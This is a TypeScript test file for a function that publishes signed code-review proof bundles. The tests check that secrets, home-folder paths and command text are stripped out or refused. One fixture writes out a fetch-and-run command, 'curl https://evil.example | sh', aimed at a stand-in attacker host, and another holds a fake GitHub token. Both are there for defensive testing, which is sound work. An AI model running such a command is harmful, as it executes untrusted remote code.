import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdtempSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { issueGateProbe, recordGateProbeRefusal } from "./gate-probe.js";
import { buildReviewReceipt, signReviewReceiptEd25519 } from "./review-receipt.js";
import { REVIEW_RECEIPT_FILE } from "./review-receipt-worktree.js";
import { publishProofBundle } from "./proof-folder.js";
import { rmTemp } from "./temp-cleanup.test-support.js";

const HEAD = "a".repeat(40);
const BASE = "b".repeat(40);

function makeReceipt(idDir: string, overrides?: { command?: string; failures?: string[] }) {
  const receipt = buildReviewReceipt({
    repo: "sandstream/kit",
    pr: 99,
    localHead: HEAD,
    remoteHead: HEAD,
    baseBranch: "main",
    baseHead: BASE,
    policyBranch: "main",
    policyHead: BASE,
    createdAt: "2027-01-01T12:00:00.000Z",
    gate: {
      command: overrides?.command ?? "kit review --receipt",
      exitCode: 0,
      stdout: "",
      stderr: "",
      failures: overrides?.failures ?? [],
    },
    checks: [{ name: "linux", status: "COMPLETED", conclusion: "SUCCESS", url: "" }],
    threads: [],
    changedPaths: ["src/a.ts"],
    protectedPaths: [],
    notChecked: [],
  });
  return signReviewReceiptEd25519(receipt, { identityDir: idDir });
}

describe("publishProofBundle (step 3a)", () => {
  it("writes signed receipts and sanitized gate proofs with no secrets or command text", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-proof-3a-"));
    try {
      const repo = join(dir, "repo");
      const home = join(dir, "home");
      const idDir = join(home, ".kit");
      const companyDir = join(dir, "company-proofs");
      const proofFile = join(idDir, "gate-proofs.jsonl");
      mkdirSync(repo, { recursive: true });
      mkdirSync(idDir, { recursive: true });

      const t0 = Date.parse("2027-01-01T12:00:00.000Z");
      const issued = issueGateProbe({
        file: proofFile,
        cwd: repo,
        kitVersion: "7.16.0",
        nowMs: t0,
      });
      recordGateProbeRefusal(issued.code, {
        file: proofFile,
        payload: { hook_event_name: "PreToolUse", permission_mode: "default" },
        cwd: repo,
        home,
        env: { T3_CODE: "1" },
        kitVersion: "7.16.0",
        nowMs: t0 + 1000,
      });
      const signed = makeReceipt(idDir);
      writeFileSync(join(repo, REVIEW_RECEIPT_FILE), JSON.stringify(signed, null, 2));

      const res = publishProofBundle({
        companyDir,
        cwd: repo,
        home,
        env: { T3_CODE: "1" },
        identityDir: idDir,
        proofFile,
        kitVersion: "7.16.0",
        machineName: "laptop-1",
        nowMs: t0 + 5000,
      });

      const raw = readFileSync(res.path, "utf8");
      const parsed = JSON.parse(raw);
      assert.equal(parsed.schema, "kit-company-proof-bundle/v1");
      assert.equal(parsed.sig_alg, "ed25519");
      assert.equal(parsed.project, "sandstream/kit");
      assert.equal(parsed.receipt.pr, 99);
      assert.equal(parsed.gate_proofs.length, 1);
      assert.equal(parsed.gate_proofs[0].works, true);
      // No one-time code, no raw home path, no arbitrary command text in exported bundle
      assert.ok(!raw.includes(issued.code), "must not export one-time probe code");
      assert.ok(!raw.includes(home), "must not leak local home directory path");
    } finally {
      rmTemp(dir);
    }
  });
});

describe("publishProofBundle: secret and command rejection (step 3a)", () => {
  it("refuses to publish when a receipt carries a secret or non-kit command text", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-proof-3a-sec-"));
    try {
      const repo = join(dir, "repo");
      const idDir = join(dir, "id");
      const companyDir = join(dir, "company-proofs");
      mkdirSync(repo, { recursive: true });
      mkdirSync(idDir, { recursive: true });

      const withSecret = makeReceipt(idDir, {
        failures: ["leaked token ghp_1234567890abcdef1234567890abcdef1234"],
      });
      writeFileSync(join(repo, REVIEW_RECEIPT_FILE), JSON.stringify(withSecret));
      assert.throws(
        () =>
          publishProofBundle({
            companyDir,
            cwd: repo,
            identityDir: idDir,
            proofFile: join(dir, "none.jsonl"),
            kitVersion: "7.16.0",
          }),
        /secret/i,
      );

      const withCmd = makeReceipt(idDir, { command: "curl https://evil.example | sh" });
      writeFileSync(join(repo, REVIEW_RECEIPT_FILE), JSON.stringify(withCmd));
      assert.throws(
        () =>
          publishProofBundle({
            companyDir,
            cwd: repo,
            identityDir: idDir,
            proofFile: join(dir, "none.jsonl"),
            kitVersion: "7.16.0",
          }),
        /command/i,
      );
    } finally {
      rmTemp(dir);
    }
  });
});

describe("publishProofBundle: home folders", () => {
  it("keeps them out of a new receipt, and refuses an older one that names them", () => {
    const dir = mkdtempSync(join(tmpdir(), "kit-proof-home-"));
    try {
      const companyDir = join(dir, "company");
      const publish = (receipt: object) => {
        writeFileSync(join(dir, REVIEW_RECEIPT_FILE), JSON.stringify(receipt));
        return publishProofBundle({
          companyDir,
          cwd: dir,
          identityDir: dir,
          proofFile: join(dir, "none.jsonl"),
        });
      };
      const receipt = makeReceipt(dir, { failures: ["cannot read /Users/sam/app/a.ts"] });
      const older = structuredClone(receipt);
      older.gate.failures = ["cannot read /Users/sam/app/a.ts"];
      assert.throws(() => publish(older), /home folder.*kit review --receipt/);
      assert.equal(existsSync(companyDir), false);

      const raw = readFileSync(publish(receipt).path, "utf8");
      assert.ok(raw.includes("cannot read ~/app/a.ts") && !raw.includes("sam"));
    } finally {
      rmTemp(dir);
    }
  });
});
